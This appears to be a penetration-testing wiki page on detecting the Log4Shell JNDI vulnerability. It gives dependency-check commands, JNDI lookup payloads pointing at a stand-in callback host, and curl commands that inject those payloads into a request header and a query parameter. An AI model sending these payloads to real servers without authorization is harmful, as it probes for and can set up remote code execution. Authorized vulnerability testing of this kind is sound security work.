---
title: Log4Shell / JNDI
description: >-
  Log4j lookup probes, callback interpretation and application dependency checks for JNDI-related exposure.
icon: bug
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Log4Shell / JNDI

{% hint style="info" %}
**What is Log4Shell / JNDI?**

Log4Shell is a Log4j 2 vulnerability where logged input can trigger a JNDI lookup in affected configurations. A lookup callback confirms interpretation or network reachability; it is not by itself proof of remote code execution. Inspect the deployed dependency and its logging path, not just a package found on disk.
{% endhint %}

Use a unique callback identifier for each input. Network policy, DNS caching, asynchronous logging and patched lookup behavior affect the observations.

<details open>

<summary>Application Dependency Checks</summary>

{% code title="Find Log4j dependency declarations" overflow="wrap" %}
```bash
rg -n 'log4j-core|log4j-api|log4j.version' pom.xml build.gradle build.gradle.kts
```
{% endcode %}

{% code title="Inspect Maven's resolved Log4j dependency" overflow="wrap" %}
```bash
mvn dependency:tree -Dincludes=org.apache.logging.log4j:log4j-core
```
{% endcode %}

{% code title="Inspect a Gradle runtime dependency path" overflow="wrap" %}
```bash
./gradlew dependencyInsight --dependency log4j-core --configuration runtimeClasspath
```
{% endcode %}

{% code title="Inspect a JAR for embedded lookup classes" overflow="wrap" %}
```bash
jar tf application.jar | rg 'log4j-core|JndiLookup.class'
```
{% endcode %}

</details>

<details open>

<summary>Lookup Markers</summary>

{% code title="LDAP lookup marker for the affected logging path" overflow="wrap" %}
```text
${jndi:ldap://callback.example:1389/probe-01}
```
{% endcode %}

{% code title="DNS lookup marker where JNDI DNS is available" overflow="wrap" %}
```text
${jndi:dns://callback.example/probe-02}
```
{% endcode %}

{% code title="Observe string lookup interpretation separately" overflow="wrap" %}
```text
${lower:LOG-MARKER}
```
{% endcode %}

</details>

<details open>

<summary>Delivery & Observation</summary>

{% code title="Submit a marker through a header that may be logged" overflow="wrap" %}
```bash
curl -i 'https://app.example/health' -H 'User-Agent: ${jndi:ldap://callback.example:1389/header-03}'
```
{% endcode %}

{% code title="Submit a query value without shell interpolation" overflow="wrap" %}
```bash
curl -G 'https://app.example/search' --data-urlencode 'q=${jndi:ldap://callback.example:1389/query-04}'
```
{% endcode %}

{% code title="Watch local DNS and LDAP listener traffic" overflow="wrap" %}
```bash
tcpdump -ni eth0 'port 53 or port 1389'
```
{% endcode %}

{% code title="Locate recorded probe identifiers in application logs" overflow="wrap" %}
```bash
rg -n 'probe-01|probe-02|header-03|query-04' application.log
```
{% endcode %}

</details>

